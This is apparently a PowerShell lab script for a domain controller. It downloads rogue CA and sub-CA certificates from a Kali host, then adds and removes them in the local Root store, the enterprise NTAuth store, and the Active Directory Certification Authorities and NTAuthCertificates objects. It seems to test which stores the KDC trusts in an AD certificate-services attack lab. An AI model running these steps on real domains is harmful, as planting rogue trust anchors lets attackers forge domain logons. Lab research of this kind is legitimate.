<#
W3E-03-dc01-h19-action.ps1
One state change or refresh action on DC01 for the H19 / NTAuth loading matrix.
  -Action fetch            download the H19 files from Kali into C:\lab\h19
  -Action root-add         certutil -addstore -f Root        (rogue CA, local Root only)
  -Action root-del         certutil -delstore Root <thumb>
  -Action ntauth-add       certutil -addstore -f -enterprise NTAuth (SubCA, registry store)
  -Action ntauth-del       certutil -delstore -enterprise NTAuth <thumb>
  -Action pulse            certutil -pulse
  -Action kdc-restart      Restart-Service kdc -Force
  -Action gpupdate         gpupdate /force + CertificateServicesClient autoenrollment task
  -Action reboot           shutdown /r /t 5
  -Action ad-add-ca        publish the rogue CA into AD CN=Certification Authorities
  -Action ad-del-ca        remove it again
  -Action ad-add-ntauth    publish the SubCA into AD NTAuthCertificates
  -Action ad-del-ntauth    remove it again
AD writes are done here with .NET DirectoryServices (no certutil -dspublish, which
failed on this build in the ESC5 block).
#>
param(
    [Parameter(Mandatory = $true)][ValidateSet('fetch','root-add','root-del','ntauth-add','ntauth-del','pulse','kdc-restart','gpupdate','reboot','ad-add-ca','ad-del-ca','ad-add-ntauth','ad-del-ntauth','ad-list')]
    [string]$Action,
    [string]$Thumb = '',
    [string]$CertFile = ''
)

$ErrorActionPreference = 'Stop'
$base = 'http://10.0.0.50:8085'
$dir = 'C:\lab\h19'
New-Item -ItemType Directory -Force -Path $dir | Out-Null
$conf = 'CN=Public Key Services,CN=Services,CN=Configuration,DC=lab,DC=local'
$caDN = "CN=Certification Authorities,$conf"
$ntDN = "CN=NTAuthCertificates,$conf"

switch ($Action) {
  'fetch' {
    foreach ($f in @(@('h19-rogue.crt','H19-rogue.cer'), @('ca.crl','rogue-ca.crl'), @('sub/sub.crt','H19-sub.cer'), @('lab-ca.crt','lab-ca.cer'))) {
      Invoke-WebRequest -Uri "$base/$($f[0])" -OutFile (Join-Path $dir $f[1]) -UseBasicParsing
      Write-Host ("fetched {0} -> {1}" -f $f[0], $f[1])
    }
  }
  'root-add' {
    $cer = Join-Path $dir 'H19-rogue.cer'
    certutil -addstore -f Root $cer 2>&1 | Write-Host
  }
  'root-del' {
    certutil -delstore Root $Thumb 2>&1 | Write-Host
  }
  'ntauth-add' {
    $cer = Join-Path $dir 'H19-sub.cer'
    certutil -addstore -f -enterprise NTAuth $cer 2>&1 | Write-Host
  }
  'ntauth-del' {
    certutil -delstore -enterprise NTAuth $Thumb 2>&1 | Write-Host
  }
  'pulse' { certutil -pulse 2>&1 | Write-Host }
  'kdc-restart' {
    Restart-Service kdc -Force
    Start-Sleep -Seconds 5
    Write-Host ("kdc=" + (Get-Service kdc).Status)
  }
  'gpupdate' {
    gpupdate /force 2>&1 | Write-Host
    $t = Get-ScheduledTask -TaskPath '\Microsoft\Windows\CertificateServicesClient\' -ErrorAction SilentlyContinue
    foreach ($x in $t) { Start-ScheduledTask -TaskPath $x.TaskPath -TaskName $x.TaskName -ErrorAction SilentlyContinue; Write-Host ("ran task " + $x.TaskName) }
    Start-Sleep -Seconds 10
    certutil -pulse 2>&1 | Write-Host
  }
  'reboot' { shutdown /r /t 5 /f; Write-Host 'rebooting' }
  { $_ -in 'ad-add-ca','ad-del-ca','ad-add-ntauth','ad-del-ntauth' } {
    $dn = if ($Action -like '*ntauth') { $ntDN } else { $caDN }
    $file = if ($Action -like '*ntauth') { Join-Path $dir 'H19-sub.cer' } else { Join-Path $dir 'H19-rogue.cer' }
    $der = [System.IO.File]::ReadAllBytes($file)
    $e = [ADSI]"LDAP://$dn"
    $add = $Action -like '*add*'
    if ($add) {
      $e.Properties['cACertificate'].Add($der)
      $e.CommitChanges()
      Write-Host "added $file to $dn"
    } else {
      $cur = @($e.Properties['cACertificate'].Value)
      $target = New-Object System.Security.Cryptography.X509Certificates.X509Certificate2 (,$der)
      # ADSI: remove the exact value (setting .Value fails with "Unspecified error")
      $removed = $false
      foreach ($v in $cur) {
        $c = New-Object System.Security.Cryptography.X509Certificates.X509Certificate2 (,([byte[]]$v))
        if ($c.Thumbprint -eq $target.Thumbprint) { $e.Properties['cACertificate'].Remove($v); $removed = $true }
      }
      $e.CommitChanges()
      Write-Host ("removed={0} remaining={1}" -f $removed, @($e.Properties['cACertificate'].Value).Count)
    }
  }
  'ad-list' {
    foreach ($dn in @($caDN, $ntDN)) {
      $e = [ADSI]"LDAP://$dn"
      $n = $e.Properties['cACertificate'].Count
      Write-Host "$dn count=$n"
      for ($i = 0; $i -lt $n; $i++) {
        $c = New-Object System.Security.Cryptography.X509Certificates.X509Certificate2 (,([byte[]]$e.Properties['cACertificate'][$i]))
        Write-Host ("  {0} {1}" -f $c.Thumbprint, $c.Subject)
      }
    }
  }
}
Write-Output "RESULT: W3E03_OK action=$Action"
